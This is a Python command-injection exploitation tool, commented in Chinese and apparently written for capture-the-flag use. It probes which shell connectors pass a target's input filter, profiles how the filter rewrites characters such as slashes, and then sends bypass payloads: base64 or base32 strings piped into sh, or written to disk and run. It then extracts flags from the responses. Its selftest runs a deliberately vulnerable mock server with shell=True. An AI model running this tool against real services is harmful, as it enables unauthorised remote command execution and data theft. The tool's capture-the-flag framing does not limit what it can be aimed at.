#!/usr/bin/env python3
"""cmdprobe —— 命令注入连接符/字符过滤器画像 + 绕过通道自动生成。

定位:实战翻车(a-06 型):拿到命令注入点后手搓电池——`;`/`&&`/`|`/`$()`/
反引号逐个试(2 轮)→发现 `/`→`_` 字符替换(1 轮)→`${PATH:0:1}` 在 dash
报 Bad substitution(1 轮)→xxd 缺失(1 轮)→base64 管道命中。每轮一条
curl。本工具把「连接符探测 → 字符过滤画像 → 绕过生成 → 执行」一条命令化。

流程:
  1. 基线:--field=--base 值发一发,记录响应。
  2. 连接符通道探测:base+<conn>+echo <MARK> 逐发,响应含 MARK = 通道活。
     连接符集: ";" / " | " / " && " / "%0a"(换行) / 反引号 / $()。
  3. 字符过滤画像(经活通道):echo A/B_C.D 看回显——
     原样=未过滤;A_B_C.D=/ 被替换(记录替换目标);缺失=整段被拦。
     附探空格被替换(${IFS} 版对照)。
  4. 绕过生成与执行(--cmd 给出时):
     - `/` 未过滤 → 直接 base+conn+cmd
     - `/` 被替换  → base64 管道 echo <b64>|base64 -d|sh
                     (b64 串含 '/' 时在命令尾补空格重编码直到无 '/';
                      并附 base32 备选:dash 环境最稳)
     - 空格被替换 → ${IFS} 版
     输出执行响应,抓 flag{...}。

用法:
  python3 cmdprobe.py --url http://h/api/convert --field input_file --base x.txt
      [--method POST] [--cookie 'k=v'] [--header 'X-API-Key: k'] [--keep 'a=b']
      [--cmd 'cat /challenge/flag.txt'] [--timeout 15] [--selftest]
"""
import argparse
import base64
import re
import secrets
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qsl, quote

try:
    import requests
except ImportError:
    print("cmdprobe.py needs `requests`", file=sys.stderr)
    sys.exit(2)

FLAG_RE = re.compile(r"flag\{[^}\s]{4,}\}|FLAG\{[^}\s]{4,}\}", re.I)

CONNECTORS = [
    ("semi", ";"),
    ("semi-sp", "; "),
    ("pipe", " | "),
    ("andand", " && "),
    ("newline", "%0a"),
    ("backtick", ""),
    ("dollar", "$()"),
]


def enc_body(pairs):
    return "&".join(f"{k}={quote(str(v), safe='/:%')}" for k, v in pairs)


def send(args, sess, payload):
    pairs = list(args.keep_items) + [(args.field, payload)]
    qs = enc_body(pairs)
    try:
        if args.method == "POST":
            r = sess.post(args.url, data=qs, timeout=args.timeout,
                          headers={"Content-Type":
                                   "application/x-www-form-urlencoded"},
                          allow_redirects=False)
        else:
            base = args.url.split("?", 1)[0]
            r = sess.get(base + "?" + qs, timeout=args.timeout,
                         allow_redirects=False)
        return r.status_code, r.text
    except Exception as e:
        return 0, f"ERR:{type(e).__name__}"


def b64_no_slash(cmd: str) -> str:
    """base64('cmd') 不含 '/'(含则补空格重编,最多 16 次;仍含则返回空)。"""
    for pad in range(16):
        b = base64.b64encode((cmd + " " * pad).encode()).decode()
        if "/" not in b:
            return b
    return ""


def run(args) -> int:
    sess = requests.Session()
    for c in args.cookie or []:
        k, _, v = c.partition("=")
        sess.cookies.set(k, v)
    for k, v in getattr(args, "_headers", []) or []:
        sess.headers[k.strip()] = v.strip()

    mark = "CMPRB" + secrets.token_hex(4)
    b_st, b_body = send(args, sess, args.base)
    print(f"[*] 基线: {b_st} len={len(b_body)}")

    # ---- 1. 连接符通道探测
    alive = []
    print("== 连接符通道探测(echo 标记回显)")
    for tag, conn in CONNECTORS:
        payload = args.base + conn + "echo " + mark
        if tag == "backtick":
            payload = args.base + "`echo " + mark + "`"
        elif tag == "dollar":
            payload = args.base + "$(echo " + mark + ")"
        st, body = send(args, sess, payload)
        ok = mark in body
        print(f"  [{'+' if ok else ' '}] {tag:9} {st} "
              f"{'标记回显,通道活' if ok else body[:60]}")
        if ok:
            alive.append((tag, conn))
    if not alive:
        print("[!] 无活通道:连接符全拦或输出不回显。"
              "→ waffp.py 画像编码通道 / OOB 外带验证盲注。")
        return 1

    # ---- 2. 字符过滤画像
    tag0, conn0 = alive[0]
    probe = "A/B_C.D:E-F"
    print(f"== 字符过滤画像(经 [{tag0}] 通道:echo {probe})")
    st, body = send(args, sess, args.base + conn0 + "echo " + probe)
    slash_replaced = None
    if probe in body:
        print("  [/ . : - 均原样回显——无字符过滤]")
    elif probe.replace("/", "_") in body:
        slash_replaced = "_"
        print("  [/ → '_' 替换!(a-06 型过滤;点/冒号/横线保留)]")
    else:
        print(f"  [?] 回显异常:{body[:80]};按未知过滤处理,建议盲注/OOB")
        slash_replaced = "?"

    # ---- 3. 绕过生成与执行
    if not args.cmd:
        print("\n[*] 未给 --cmd;手工构造参考:")
        print(f"    直接: {args.base}{conn0}<命令>")
        if slash_replaced == "_":
            demo = b64_no_slash("cat /etc/hostname") or "<含/无法消除,用base32>"
            print(f"    base64 管道: {args.base}{conn0}echo {demo}|base64 -d|sh")
        return 0

    print(f"\n== 执行 --cmd({args.cmd!r})")
    if slash_replaced is None:
        payload = f"{args.base}{conn0}{args.cmd}"
        st, body = send(args, sess, payload)
        print(f"  [直接通道 {tag0}] {st}\n{body[:1500]}")
        fm = FLAG_RE.search(body)
        if fm:
            print(f"\n[HIT-FLAG] {fm.group(0)}")
        return 0

    if slash_replaced == "_":
        b64s = b64_no_slash(args.cmd)
        b32 = base64.b32encode(args.cmd.encode()).decode()
        cands = []
        if b64s:
            cands.append(("base64 管道",
                          f"{args.base}{conn0}echo {b64s}|base64 -d|sh"))
        if b32:
            cands.append(("base32 管道",
                          f"{args.base}{conn0}echo {b32}|base32 -d|sh"))
        if b64s:  # | 被拦时的落盘回退(全程无 / 无 |)
            cands.append(("base64 落盘",
                          f"{args.base}{conn0}echo {b64s} > .c"
                          f"{conn0}base64 -d .c > .s{conn0}sh .s"))
        if b32:
            cands.append(("base32 落盘",
                          f"{args.base}{conn0}echo {b32} > .c"
                          f"{conn0}base32 -d .c > .s{conn0}sh .s"))
        for name, payload in cands:
            st, body = send(args, sess, payload)
            fm = FLAG_RE.search(body)
            print(f"  [{name}] {st} {'FLAG!' if fm else ''}\n{body[:1500]}")
            if fm:
                print(f"\n[HIT-FLAG] {fm.group(0)}")
                return 0
            if args.cmd[:16] in body or "uid=" in body:
                print("  [+] 该通道有输出,核对上方内容")
                return 0
    print("[!] 均无输出——换盲注/OOB(cmdrelay.py)或人工核对过滤。")
    return 1


# ---------------- selftest ----------------
class _Mock(BaseHTTPRequestHandler):
    """模拟内部转换服务(a-06 型):/ → _ 替换、&&/$(/` 拦截、; 与 | 放行。
    profile=strict 时连 | 也拦(回归"落盘执行"回退)。"""
    profile = "real"

    def log_message(self, *a):
        pass

    def _json(self, d, status=200):
        import json
        b = json.dumps(d).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        f = dict(parse_qsl(self.rfile.read(n).decode()))
        inp = f.get("input_file", "")
        bad = ["&&", "$(", "`"] + (["|"] if self.profile == "strict" else [])
        if any(x in inp for x in bad):
            return self._json({"error": "blocked"}, 403)
        inp = inp.replace("/", "_")
        try:
            out = subprocess.run(
                "echo Converting to format: pdf; " + inp,
                shell=True, capture_output=True, text=True, timeout=10)
            body = out.stdout + out.stderr
        except Exception as e:
            body = str(e)
        self._json({"output": body, "status": "success"})


def selftest() -> int:
    import os
    os.chdir("/tmp")           # 落盘回退会写 .c/.s,别污染 repo
    with open("/tmp/cmdprobe_flag.txt", "w") as fh:
        fh.write("flag{cmdprobe-selftest-ok}\n")
    ok_all = True
    for profile, want in (("real", "base64 管道"),
                          ("strict", "base64 落盘")):
        srv = HTTPServer(("127.0.0.1", 0), _Mock)
        _Mock.profile = profile
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        ap = argparse.Namespace(
            url=f"http://127.0.0.1:{port}/convert", field="input_file",
            base="x.txt", method="POST", cookie=[],
            keep_items=[("output_format", "pdf")], _headers=[],
            timeout=10, cmd="cat /tmp/cmdprobe_flag.txt")
        import io, contextlib
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = run(ap)
        out = buf.getvalue()
        checks = [
            ("semi 通道识别", "[+] semi" in out),
            ("/→_ 替换识别", "/ → '_' 替换" in out),
            (f"{want} 出旗", "[HIT-FLAG] flag{cmdprobe-selftest-ok}" in out),
            ("rc=0", rc == 0),
        ]
        for name, c in checks:
            print(f"  [{profile}:{'PASS' if c else 'FAIL'}] {name}")
            ok_all &= c
        if not all(c for _, c in checks):
            print("---- 输出 ----\n" + out)
        for junk in ("/tmp/.c", "/tmp/.s"):
            try:
                os.unlink(junk)
            except OSError:
                pass
        srv.shutdown()
    print("[selftest]", "全部 PASS" if ok_all else "存在 FAIL——禁止带病上场")
    return 0 if ok_all else 1


def main():
    ap = argparse.ArgumentParser(prog="cmdprobe",
                                 description="命令注入过滤器画像+绕过生成")
    ap.add_argument("--url", required=not "--selftest" in sys.argv)
    ap.add_argument("--field", required=not "--selftest" in sys.argv,
                    help="注入参数名")
    ap.add_argument("--base", default="x.txt", help="参数基值")
    ap.add_argument("--method", default="POST", choices=["POST", "GET"])
    ap.add_argument("--cookie", action="append")
    ap.add_argument("--header", action="append",
                    help="附加头,如 'X-API-Key: k'")
    ap.add_argument("--keep", default="", help="其余表单字段 k=v,k=v")
    ap.add_argument("--cmd", default="", help="要执行的最终命令")
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()
    if args.selftest:
        return selftest()
    args.keep_items = []
    for kv in (args.keep.split(",") if args.keep else []):
        if kv:
            k, _, v = kv.partition("=")
            args.keep_items.append((k, v))
    if getattr(args, "header", None):
        # --header 影响的是会话头;run 里通过 keep_items 之外的方式加
        args._headers = [tuple(h.split(":", 1)) for h in args.header if ":" in h]
    else:
        args._headers = []
    return run(args)


if __name__ == "__main__":
    sys.exit(main())
